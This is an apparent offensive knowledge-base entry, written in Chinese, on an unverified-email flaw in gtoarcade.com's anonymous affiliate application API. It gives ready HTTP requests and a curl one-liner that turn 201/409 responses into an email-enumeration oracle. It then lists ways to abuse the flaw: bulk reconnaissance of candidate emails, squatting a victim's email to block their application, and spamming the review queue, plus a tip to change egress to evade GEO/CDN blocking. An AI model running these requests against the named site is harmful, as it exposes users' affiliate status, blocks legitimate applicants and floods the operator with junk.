# gtoarcade.com 匿名 affiliate 申请接口：无邮箱归属校验（抢占申请 + 409 邮箱级枚举 oracle）

## 前置条件
- 目标：gtoarcade.com（玩家端 API，NestJS 风格 JSON 响应：statusCode/data/success/message）
- **无需登录、无需任何凭据**，POST /api/v1/affiliate/apply 匿名可达，无 captcha
- 服务端不校验邮箱归属：不发验证邮件、不要求点击链接，任意邮箱可直接创建申请
- 请求体结构（缺失会 400）：email / name{first,last} / socialMedia（可空对象或带任意社交链接）

## 请求与判据
### 1) 创建/抢占申请（任意邮箱，匿名）
POST /api/v1/affiliate/apply HTTP/1.1
Host: gtoarcade.com
Content-Type: application/json

{"email":"victim@example.com","name":{"first":"Aff","last":"Test"},"socialMedia":{"instagram":"https://instagram.com/x"}}

→ HTTP/1.1 201
{"statusCode":201,"success":true,"data":{"applicationId":"6aeb3acb119c7488d4620c18","status":"pending"},"message":"Partnership application submitted successfully..."}

判据：201 = 该邮箱此前无 affiliate 申请（**注意：会真的写入一条 pending 申请**）；status 恒为 pending，等待人工审批。

### 2) 同邮箱重复提交（oracle 判据）
同 1) 原样重发 → HTTP/1.1 409
{"statusCode":409,"success":false,"message":"An application with this email already exists. Please wait for review."}

判据：409 + 固定文案 "An application with this email already exists" = 该邮箱已有 affiliate 申请。201/409 差分构成匿名『该邮箱是否已有 affiliate 申请』枚举 oracle。

### 3) 验证申请按邮箱绑定到玩家账号
用该邮箱注册的玩家会话：
GET /api/v1/affiliate/status HTTP/1.1
Host: gtoarcade.com
Authorization: Bearer <该邮箱玩家的 accessToken>

→ 200 {"hasApplication":true,"status":"pending"}
说明：匿名提交的申请会自动挂到同邮箱的玩家账号上（无需该账号参与提交）。

## curl 快速判定
curl -sS -o /dev/null -w '%{http_code}\n' -X POST https://gtoarcade.com/api/v1/affiliate/apply \
  -H 'Content-Type: application/json' \
  -d '{"email":"<候选邮箱>","name":{"first":"Aff","last":"Test"},"socialMedia":{"instagram":"https://instagram.com/x"}}'
# 201=空闲（真写入！）；409=已有 affiliate 申请

## 利用面
1) 枚举：批量 POST 候选邮箱，409/201 差分判定是否已申请过 affiliate（适合做 affiliate 名单/合作方邮箱侦察）。注意 201 会真的写库，**每个空闲候选只能打一次**，打过的邮箱要记账避免后续误判。
2) 抢占占位（DoS）：先对目标邮箱提交一条申请 → 真实机主后续申请同邮箱被 409 拒绝，pending 占位会一直存在到审批完成，期间机主无法正常申请。
3) 批量写入：实测连续 6 个不同邮箱全部 201，无明显速率限制，可批量制造垃圾 pending 申请（污染审批队列）。

## 失败时常见原因
- 400：请求体字段缺失/结构不对（需 email + name.first/name.last；socialMedia 可为 {}）
- 409 但你以为邮箱空闲：该邮箱此前已被（你自己或他人）抢占过，换全新邮箱对照复测
- 201 但目标侧无邮件：本接口设计上就不发验证邮件，属预期行为，不是失败
- 目标同类站点若开启了邮箱验证流程（先发 verify 邮件再允许提交）或 captcha，则本条不成立
- GEO/CDN 拦截：换非受限出口直连；同站 forgot-password 枚举条目已实测围栏不覆盖 /api/v1 面

## 边界与关联
- 影响限于 affiliate 申请人资质/流程（低危），不涉及资金面
- 同站注册账号存在性枚举见 kb「gtoarcade.com /api/v1/user/forgot-password 响应差分账号枚举 oracle」（id 633）；通用「匿名注册/申请接口作存在性 oracle」手法见 kb id 275（dysaas）